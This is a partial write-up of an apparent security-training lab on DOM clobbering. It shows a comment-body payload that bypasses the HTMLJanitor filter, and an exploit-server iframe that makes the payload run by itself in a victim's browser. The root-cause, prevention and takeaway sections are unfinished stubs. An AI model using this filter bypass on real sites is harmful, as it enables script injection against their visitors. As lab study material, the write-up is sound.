# Clobbering DOM Attributes to Bypass HTML Filters

> Status: partial writeup. Sections marked TODO are not completed yet.

## Lab Overview

**Category:** DOM-based vulnerabilities (DOM clobbering)

The lab uses the HTMLJanitor library, which is vulnerable to DOM clobbering.

### Goal

Construct a vector that bypasses the filter and uses DOM clobbering to inject a vector that calls the `print()` function. The exploit server may be needed to make the vector auto-execute in the victim's browser.

## Recon

Noticed these scripts:

- `/resources/js/htmlJanitor.js`
- `/resources/js/loadCommentsWithHtmlJanitor.js`

TODO: not completed yet (how the filter works and why the clobbering bypasses it).

## Exploitation

Payload in the comment body:

```html
<form id=x tabindex=0 onfocus=print()><input id=attributes>
```

Payload on the exploit server:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/post?postId=3" onload="setTimeout(()=>this.src=this.src+'#x',500)">
```

TODO: not completed yet (step-by-step explanation and confirmation that the lab was solved).

## Root Cause

TODO: not completed yet

## Prevention

TODO: not completed yet

## Key Takeaways

TODO: not completed yet
